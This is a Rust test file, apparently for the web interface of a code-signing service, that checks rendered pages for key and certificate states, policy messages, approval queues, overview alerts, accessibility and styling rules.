fn a_key_that_is_off_where_its_kept_is_shown_as_off() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let keys = page("keys-off-where-kept");
    let label = "data-tone=\"bad\">Off where it\u{2019}s kept</span>";
    assert_eq!(keys.matches(label).count(), 1);
    assert!(keys.contains("data-tone=\"warn\" aria-labelledby=\"halt-heading\""));
    assert!(keys.contains("No other key is used instead."));
    assert!(!keys.contains("Nobody can download what it signed"));
    let key = page("key-off-where-kept");
    assert!(key.contains("This key is off where it\u{2019}s kept"));
    assert!(!page("key-detail").contains("kept-off-heading"));
}
/// AT-POL-08: with several projects, each missing policy is under its own project, and a wrong name is put right where it's written.
#[test]
fn a_missing_policy_is_listed_under_its_project() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let policies = page("policies-missing-in-projects");
    for text in [
        "3 projects aren\u{2019}t ready for files yet",
        "<strong>Finance:</strong> <code>finance-auto</code> and <code>finance-review</code>. A key custodian has to",
        "<strong>Payroll:</strong> <code>payroll-review</code></li>",
        "No project has the ID <code>00000000-0000-0000-0000-000000000021</code>",
        "<code data-whole>--projects</code> file for any other",
        "block in <code>config.toml</code>",
    ] {
        assert!(policies.contains(text), "{text}");
    }
    assert!(
        !policies.contains("lab-auto")
            && !policies.contains("can\u{2019}t be signed until this is fixed")
    );
    let home = page("overview-unready");
    assert!(home.contains("unready-heading") && home.contains("<code>payroll-review</code>."));
    assert!(!page("overview-administrator").contains("unready-heading"));
}
/// AT-KEY-09: "Ready to activate" is only for a key that somebody can activate.
#[test]
fn a_key_that_cant_be_activated_says_what_is_missing() {
    use crate::manage::key_state;
    let missing = ("warn", "Issuer missing");
    assert_eq!(key_state(&stranger(), false, NOW), missing);
    let mut ready = stranger();
    ready.trust = TrustTier::Private;
    assert_eq!(key_state(&ready, false, NOW).1, "Ready to activate");
    assert_eq!(key_state(&ready, true, NOW).1, "Certificate revoked");
    let later = NOW + 301 * 86_400;
    assert_eq!(key_state(&ready, false, later).1, "Certificate expired");
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let key = page("key-issuer-missing");
    assert!(key.contains("Issuer missing</span>"));
    assert!(!key.contains("Ready to activate") && !key.contains(">Activate key<"));
    assert!(key.contains("Load it again, together with every other certificate you were sent."));
    let keys = page("keys-waiting");
    assert_eq!(keys.matches("Ready to activate").count(), 1);
    assert_eq!(keys.matches("Issuer missing").count(), 1);
    // One whose certificate was revoked can't be activated either, and says so where it says how long it lasts.
    let mut record = ready.clone();
    record.chain = vec![];
    let said = Some(brigalow_crypto::revocation::Standing::Revoked);
    let gone = key_page(&record, false)
        .with_revoked(&record, crate::manage::Revoked::of(said, &[]), NOW)
        .render()
        .unwrap();
    assert!(gone.contains("Certificate revoked</span>") && gone.contains(">Revoked</span>"));
    assert!(!gone.contains(">Activate key<") && !gone.contains("212 days left"));
}
/// AT-POL-06: what the page says after somebody makes a policy is true for that one.
#[test]
fn a_new_policy_never_sends_anybody_on_a_needless_errand() {
    use crate::manage::what_now;
    let key = signing_key(103, KeyState::Active, Purpose::Intake);
    let used = [
        (key.project, "uploads".to_string(), Uses::AUTOMATIC),
        (key.project, "uploads-reviewed".to_string(), Uses::REVIEWED),
    ];
    let now = what_now(&upload_policy(1, "uploads", &key), &used, false);
    assert!(
        now.contains("In use for uploads that pass every check") && now.contains("nothing else")
    );
    assert!(!now.contains("ask whoever") && !now.contains("Ask whoever"));
    let offline = what_now(&upload_policy(1, "uploads", &key), &used, true);
    assert!(offline.contains("opens a release window") && !offline.contains("nothing else"));
    // Nothing reads files with this one, so it can't be used for the ones somebody has to read.
    let mut reviewed = upload_policy(1, "uploads-reviewed", &key);
    assert!(what_now(&reviewed, &used, false).contains("can\u{2019}t use it"));
    reviewed.approval = Some(Rule {
        approvers: vec!["role:approver".into()],
        required: 1,
        ttl_seconds: 86_400,
    });
    assert!(
        what_now(&reviewed, &used, false).contains("In use for uploads a person has to approve")
    );
    let other = what_now(&upload_policy(1, "uploads-2027", &key), &used, false);
    assert!(other.contains("put its name in the settings") && !other.contains("ipelines"));
    let mut release = upload_policy(1, "release", &key);
    release.purpose = Purpose::Release;
    assert_eq!(
        what_now(&release, &used, false),
        "Pipelines can use it now."
    );
    assert!(what_now(&release, &used, true).contains("release window open"));
}
/// AT-KEY-11 and AT-POL-04: whoever can be the second person sees that something waits, in the menu and on the Overview.
#[test]
fn the_second_person_sees_that_something_waits() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let waits = page("overview-second-person");
    for text in [
        "2 policies are waiting for you to confirm",
        "1 key is waiting for you to activate",
        ", 2 waiting for you to confirm</span>",
        ", 1 waiting for you to activate</span>",
        "/keys/00000000-0000-0000-0000-000000000065\">Open the key</a>",
    ] {
        assert!(waits.contains(text), "{text}");
    }
    let quiet = page("overview-administrator");
    assert!(!quiet.contains("waiting for you to"));
    assert_eq!(
        page("keys-waiting")
            .matches("<small>Waiting for you to activate it</small>")
            .count(),
        1
    );
    for (to_confirm, to_activate) in [(1, vec![]), (0, vec![Uuid::nil()])] {
        let shell = Shell {
            to_admit: 0,
            to_confirm,
            to_activate,
            ..administrator("overview")
        };
        let page = HomeTemplate {
            shell,
            uploads: None,
            ..overview("priya")
        };
        assert!(!page
            .render()
            .unwrap()
            .contains("Nothing needs you right now."));
    }
}
#[test]
fn nobody_is_told_there_are_no_scripts_when_they_just_cant_see_them() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    for name in ["overview-key-off-custodian", "scripts-custodian"] {
        let page = page(name);
        assert!(!page.contains("No scripts yet"), "{name}");
        assert!(page.contains("You can only see files that you uploaded."));
    }
    assert!(page("overview-setup").contains("No scripts yet."));
}
#[test]
fn small_words_are_right_where_people_read_them() {
    assert_eq!(crate::people::starting("you"), "You");
    // A sign-in ID is shown as it is.
    assert_eq!(crate::people::starting("young@example"), "young@example");
    // Nobody is told to do what has just happened, or promised that it did.
    let (back, here) = (
        crate::web::signed_out_advice(true),
        crate::web::signed_out_advice(false),
    );
    assert!(back.contains("should have signed you out") && !back.contains("sign out of your"));
    assert!(here.contains("sign out of your work account"));
    // Files wait, so people aren't told to stop sending them.
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let waits = page("scripts-waits");
    assert!(waits.contains("You can still upload.") && !waits.contains("Wait until that"));
    // In lab mode, a key that no policy can have isn't offered, and the page says why.
    let lab = page("policies-lab");
    let form = lab.split_once("<h2>Create a policy</h2>").unwrap().1;
    assert!(!form.contains("<option value=\"00000067"));
    assert!(form.contains("This server is in lab mode"));
    assert!(!page("policies").contains("lab mode"));
}
#[test]
fn a_certificate_that_renews_itself_never_asks_anyone_to_renew_it() {
    let mut key = signing_key(1, KeyState::Active, Purpose::Intake);
    assert_eq!(crate::manage::expiry_status(&key, NOW).1, "None yet");
    key.profile_ekus = vec!["1.3.6.1.4.1.311.97.1".into()];
    assert_eq!(
        crate::manage::expiry_status(&key, NOW),
        ("ok", "Renews itself".to_string(), false)
    );
    // The menu is on every page, so one odd record can't be allowed to break it.
    assert_eq!(
        crate::manage::ending_soon(
            vec![(Uuid::nil(), vec![]), (Uuid::nil(), vec![1, 2, 3])],
            NOW
        ),
        Vec::<Uuid>::new()
    );
}

#[test]
fn every_page_uses_one_frame_and_no_inline_styles() {
    let guides = guides()
        .into_iter()
        .map(|(s, html)| (format!("help-{s}"), html));
    let pages = pages().into_iter().map(|(n, html)| (n.to_string(), html));
    for (name, html) in pages.chain(guides) {
        if let Ok(dir) = std::env::var("BRIGALOW_UI_DIR") {
            std::fs::write(format!("{dir}/{name}.html"), &html).unwrap();
        }
        assert_eq!(html.matches("<h1>").count(), 1, "{name}: one page title");
        assert!(!html.contains(" style="), "{name}: blocked by our own CSP");
        let signed_in = !name.starts_with("sign-in") && !name.starts_with("error");
        assert_eq!(html.contains("aria-label=\"Primary\""), signed_in, "{name}");
        assert_eq!(html.contains(">Sign out<"), signed_in, "{name}");
        // At most one solid button competes for attention, apart from one per row to act on.
        let solid = html.matches("data-variant=\"solid\"").count();
        let in_rows = html.matches(" data-row-action").count();
        assert!(solid - in_rows <= 1, "{name}");
    }
}
/// An assessor reads these beside the product. A row with a cell missing, a folder nobody lists or a test that doesn't
/// exist makes them doubt the rest.
#[test]
fn the_documents_have_no_gaps_an_assessor_would_find() {
    let docs = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../docs");
    let read = |path: &std::path::Path| std::fs::read_to_string(path).unwrap();
    let tests = read(&docs.join("acceptance-tests.md"));
    let mut files = vec![];
    for folder in std::fs::read_dir(docs.join("documents/source")).unwrap() {
        for file in std::fs::read_dir(folder.unwrap().path()).unwrap() {
            files.push(file.unwrap().path());
        }
    }
    assert!(files.len() >= 9);
    for file in files
        .iter()
        .filter(|f| f.extension().is_some_and(|e| e == "md"))
    {
        let (text, name) = (read(file), file.display());
        let (mut cells, mut code) = (None, false);
        for (number, line) in text.lines().enumerate() {
            code ^= line.trim_start().starts_with("```");
            if code || !line.trim_start().starts_with('|') {
                cells = None;
                continue;
            }
            // Between backticks, a bar is only a bar.
            let plain: String = line.split('`').step_by(2).collect();
            let here = plain.replace("\\|", "").matches('|').count();
            let first = *cells.get_or_insert(here);
            assert_eq!(here, first, "{name}:{}: {line}", number + 1);
        }
        for word in text.split(|c: char| !(c.is_ascii_alphanumeric() || c == '-')) {
            if word.starts_with("AT-") && word.ends_with(|c: char| c.is_ascii_digit()) {
                assert!(
                    tests.contains(word),
                    "{name} names {word}, and no test has that name"
                );
            }
        }
    }
    let evidence = read(&docs.join("documents/source/evidence/01-evidence.md"));
    for proof in std::fs::read_dir(docs.join("proof")).unwrap() {
        let proof = proof.unwrap();
        if proof.path().is_dir() {
            let name = proof.file_name().into_string().unwrap();
            assert!(
                evidence.contains(&format!("| `{name}` |")),
                "docs/proof/{name}"
            );
        }
    }
}
/// A file's name covers its row, so without this, choosing the build it came from would open the file.
#[test]
fn other_links_in_a_row_stay_above_the_one_that_covers_it() {
    let rule = ".table tr:has(.cell-link) :is(code, a:not(.cell-link)) {\n  z-index: 1;";
    assert!(CSS.contains(rule));
    let page = pages().into_iter().find(|(n, _)| *n == "signed-files");
    let page = page.unwrap().1;
    assert!(page.contains("/folders/") && page.contains("tools, build 20261223.4</a>"));
}
/// Dates that are out of sight still show, and one choice takes them off without losing the rest of the search.
#[test]
fn dates_in_use_show_and_come_off() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let dated = page("signed-files-dates");
    assert!(dated.contains(", 1 in use</span>"));
    assert!(dated.contains("/signed?read=no&q=Sam\">1 December 2026 to 31 December 2026<span"));
    // Everything is in one form, so it works by keyboard and without scripts.
    let form = dated.split("data-dates").nth(1).unwrap();
    let form = form.split("</form>").next().unwrap();
    for name in ["read", "q", "from", "to", "from_at", "to_at"] {
        assert!(form.contains(&format!("name=\"{name}\"")), "{name}");
    }
    assert!(form.contains("value=\"2026-12-01\"") && form.contains("<summary>"));
    let mut log = audit();
    log.dates = Some(("From 1 December 2026".into(), "q=Sam".into()));
    let log = log.render().unwrap();
    assert!(log.contains("/audit?show=all&q=Sam\">From 1 December 2026<span"));
    assert!(log.contains(", 1 in use</span>"));
    let plain = page("signed-files");
    assert!(!plain.contains("in use</span>") && !plain.contains("class=\"chips\""));
}
#[test]
fn a_project_auditor_sees_numbers_and_reviewers_without_org_wide_audit_links() {
    let entry = crate::register::Entry {
        id: Uuid::from_u128(1),
        name: "Restart-IIS.ps1".into(),
        path: None,
        source: None,
        signed: Some(When(NOW - 90_000)),
        approved_by: Some("Alex Chen".into()),
        who: "Sam Riley".into(),
        build: None,
        reference: None,
        deleted: false,
        since: Some(crate::intake::NOW_BLOCKED),
        later: None,
        owner: None,
        due: None,
    };
    let mut page = crate::register::sample(shell("scripts"), vec![entry], "blocked");
    page.audits = true;
    page.total = 1;
    let html = page.render().unwrap();
    assert!(html.contains("/signed/numbers"));
    assert!(html.contains("/signed/reviewers"));
    assert!(!html.contains("/signed/block-list"));
    assert!(!html.contains("/help/audit#block-list"));
    // Somebody without Auditor anywhere sees neither button.
    page.audits = false;
    let html = page.render().unwrap();
    assert!(!html.contains("/signed/numbers"));
    assert!(!html.contains("/signed/reviewers"));
    // An organisation-wide auditor sees the block list too.
    let mut wide = crate::register::sample(administrator("scripts"), vec![], "blocked");
    wide.total = 1;
    let html = wide.render().unwrap();
    assert!(html.contains("/signed/numbers"));
    assert!(html.contains("/signed/reviewers"));
    assert!(html.contains("/signed/block-list"));
}
/// Consistent type is a rule in design.md, so it is checked instead of remembered.
#[test]
fn type_comes_only_from_the_shared_scale() {
    let sizes = CSS.lines().filter(|l| l.starts_with("  --text-")).count();
    assert_eq!(sizes, 5, "the scale has five sizes");
    for line in CSS.lines().map(str::trim) {
        let value = |name: &str| line.strip_prefix(name).map(str::trim);
        if let Some(size) = value("font-size:") {
            assert!(size.starts_with("var(--text-"), "{line}");
        }
        if let Some(weight) = value("font-weight:") {
            assert!(
                weight.starts_with("var(--weight-") || matches!(weight, "400;" | "100 900;"),
                "{line}"
            );
        }
        if let Some(family) = value("font-family:") {
            assert!(
                family.starts_with("var(--ui-font-")
                    || matches!(family, "\"Geist\";" | "\"IBM Plex Mono\";"),
                "{line}"
            );
        }
        assert!(
            !line.starts_with("font:") || line == "font: inherit;",
            "{line}"
        );
    }
}

#[test]
fn approvals_queue_marks_key_off_items_and_puts_signable_first() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;

    let mixed = page("approvals-key-off");
    // "Review the next file" jumps to the signable item, not the key-off one.
    assert!(mixed.contains("href=\"/orgs/x/scripts/live\">Review the next file</a>"));
    let live_at = mixed.find("Restart-PrintSpooler.ps1").unwrap();
    let dead_at = mixed.find("Old-Script.ps1").unwrap();
    assert!(
        live_at < dead_at,
        "signable items must precede key-off items"
    );
    assert_eq!(mixed.matches(">Key off or expired</span>").count(), 2);
    assert_eq!(mixed.matches("Can\u{2019}t be signed").count(), 2);

    let all_off = page("approvals-all-key-off");
    assert!(!all_off.contains("Review the next file"));
    assert!(!all_off.contains("Open the next folder"));
    assert!(all_off.contains(">Key off or expired</span>"));
    assert!(all_off.contains("Can\u{2019}t be signed"));
}

#[test]
fn overview_shows_key_email_and_threat_alerts_and_hides_empty_state() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;

    let quiet = page("overview-without-scripts");
    assert!(quiet.contains("Nothing needs you right now."));

    let alerts = page("overview-alerts");
    assert!(alerts.contains("A clock is wrong") && alerts.contains("are 74 minutes apart"));
    assert!(!page("overview-administrator").contains("A clock is wrong"));
    assert!(alerts.contains("2 signing certificates are ending soon or expired"));
    assert!(alerts.contains("/keys\">See keys</a>"));
    assert!(alerts.contains("Emails aren\u{2019}t getting through"));
    assert!(alerts.contains("/email\">Check email</a>"));
    assert!(alerts.contains("1 threat list problem needs attention"));
    assert!(alerts.contains("/threats\">Check threat lists</a>"));
    for (text, link) in [
        (
            "2 requests close in the next day, with no decision yet",
            "/requests\">See who can decide</a>",
        ),
        (
            "1 file has been checking for over 15 minutes",
            ">Setup 4.2.msi</a>",
        ),
        (
            "Scripts aren\u{2019}t being tried on Windows",
            "SOP 23 in the",
        ),
        (
            "7 files couldn\u{2019}t be finished in the last 3 days",
            ">Get-Report-05.ps1</a></li><li>and 2 more</li>",
        ),
    ] {
        assert!(alerts.contains(text) && alerts.contains(link), "{text}");
    }
    assert!(alerts.contains("The list of known malware is 12 days old"));
    assert!(!alerts.contains("Nothing needs you right now."));

    // Every alert counter alone suppresses the empty-state message in a non-portal org.
    let base = || Shell {
        scripts: false,
        can_upload: false,
        to_review: 0,
        to_admit: 0,
        now_blocked: 0,
        to_read: 0,
        failing_feeds: vec![],
        expiring_keys: 0,
        email_failing: false,
        webhooks_late: None,
        threat_problems: 0,
        ..administrator("overview")
    };
    let render_with = |s: Shell| {
        HomeTemplate {
            ending_keys: s.expiring_keys,
            shell: s,
            can_manage: false,
            uploads: None,
            ..overview("alex")
        }
        .render()
        .unwrap()
    };
    assert!(render_with(base()).contains("Nothing needs you right now."));
    let cases = [
        Shell {
            to_review: 1,
            ..base()
        },
        Shell {
            to_admit: 1,
            ..base()
        },
        Shell {
            now_blocked: 1,
            ..base()
        },
        Shell {
            to_read: 1,
            ..base()
        },
        Shell {
            failing_feeds: vec!["SIEM".into()],
            ..base()
        },
        Shell {
            expiring_keys: 1,
            ..base()
        },
        Shell {
            email_failing: true,
            ..base()
        },
        Shell {
            threat_problems: 2,
            ..base()
        },
        Shell {
            webhooks_late: Some((1, late())),
            ..base()
        },
    ];
    let rendered: Vec<String> = cases.into_iter().map(render_with).collect();
    for (i, html) in rendered.iter().enumerate() {
        assert!(
            !html.contains("Nothing needs you right now."),
            "case {i} falsely showed empty state"
        );
    }
    assert!(rendered[5].contains("1 signing certificate is ending soon or expired"));
    assert!(rendered[7].contains("2 threat list problems need attention"));
    assert!(rendered[8].contains("1 message to your other system hasn’t arrived"));
    assert!(rendered[8]
        .contains("The receiver didn’t answer within 3 seconds. Files are still signed."));
}

#[test]
fn folder_page_explains_key_off_without_zip_or_false_deletion() {
    let page = pages()
        .into_iter()
        .find(|(n, _)| *n == "folder-key-off")
        .unwrap()
        .1;
    assert!(!page.contains("/signed?from="));
    assert!(!page.contains("Brigalow no longer keeps them"));
    assert!(!page.contains("Review the next file"));
    assert!(page.contains("Downloads stopped"));
    assert!(page.contains(
        "2 signed files can\u{2019}t be downloaded because the signing key was turned off"
    ));
    assert!(page.contains("1 file waiting for a reviewer can\u{2019}t be signed because the signing key is off or its certificate has expired"));
    assert!(page.contains("Downloads stopped: signing key turned off"));
    assert!(page.contains("Can\u{2019}t be signed: signing key off or expired"));
}
